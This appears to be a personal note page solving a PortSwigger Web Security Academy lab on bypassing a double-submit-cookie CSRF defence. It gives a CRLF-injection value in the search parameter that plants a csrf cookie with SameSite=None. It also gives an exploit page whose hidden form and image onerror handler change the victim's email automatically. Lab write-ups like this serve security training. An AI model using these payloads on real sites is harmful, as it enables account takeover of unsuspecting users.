---
title: "CSRF with Duplicated Token in a Double-Submit Cookie | PortSwigger"
description: >-
  CSRF with Duplicated Token in a Double-Submit Cookie notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: repeat
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# CSRF with Duplicated Token in a Double-Submit Cookie

### CSRF Where Token Is Duplicated in Cookie

{% embed URL="https://portswigger.net/web-security/CSRF/bypassing-token-validation/lab-token-duplicated-in-cookie" %}

#### Description

The email change functionality of this lab is vulnerable to a CSRF attack. The site tries to use the fragile technique of **"double submission"**: the same CSRF token is present in both a form field and a cookie. This protection is insufficient if an attacker can forge a cross-site query that sends a `CSRF` field containing the same value.

#### Objective

Hosting an HTML page on your **server** that, when the visitor displays, will automatically submit a POST request to change its email address (resolve the lab).

#### Access (credentials)

You can connect with: `wiener: peter`

#### Important Observations from Testing

* The value of the CSRF token in the form and the cookie value are identical.

<figure><img src="../../.gitbook/assets/{A3218078-13B3-4C73-9A10-813EFAC89345}.png" alt=""><figcaption></figcaption></figure>

#### Example of CRLF Injection (in the `search` Address Bar or Parameter)

<figure><img src="../../.gitbook/assets/{8DD3F6C9-958F-4354-AF2F-910DC7788C95}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/{D899D3B8-734D-4EAD-8E24-41CB546AF894}.png" alt="" width="421"><figcaption></figcaption></figure>

```
hello%0d%0aSet-Cookie:%20csrfKey=qzAd1Kd7ItFul6Ix3H1S3LSXicK8KCfO
```

<figure><img src="../../.gitbook/assets/{C1986027-DA73-4D03-B999-244597E18743}.png" alt=""><figcaption></figcaption></figure>

* To force the cookie to be sent in a cross-site context, it is useful to set `SameSite=None` on the cookie.

```
hello Set-Cookie: csrfKey=qzAd1Kd7ItFul6Ix3H1S3LSXicK8KCfO; SameSite=none

hello%0d%0aSet-Cookie:%20csrfKey%3dqzAd1Kd7ItFul6Ix3H1S3LSXicK8KCfO%3b%20SameSite%3dnone
```

#### Exploit HTML to Deposit on the Exploit Server

Here is an example of a page that puts the CSRF token value in the `CSRF` field, defines the targeted email, and then submits the form automatically by taking advantage of the image query (which triggers the attempt to write the cookie via the search):

```html
<form class="login-form" name="change-email-form" action="https://0a0c00eb04620591804903aa00c900fd.web-security-academy.net/my-account/change-email" method="POST">
      <input type="hidden" name="email" value="hacked@jord4n.pro">
      <input required="" type="hidden" name="csrf" value="qzAd1Kd7ItFul6Ix3H1S3LSXicK8KCfO">
</form>

<img  src="https://0a0c00eb04620591804903aa00c900fd.web-security-academy.net/?search=hello%0d%0aSet-Cookie:%20csrf%3dqzAd1Kd7ItFul6Ix3H1S3LSXicK8KCfO%3b%20SameSite%3dnone" onerror="document.forms[0].submit();">
```
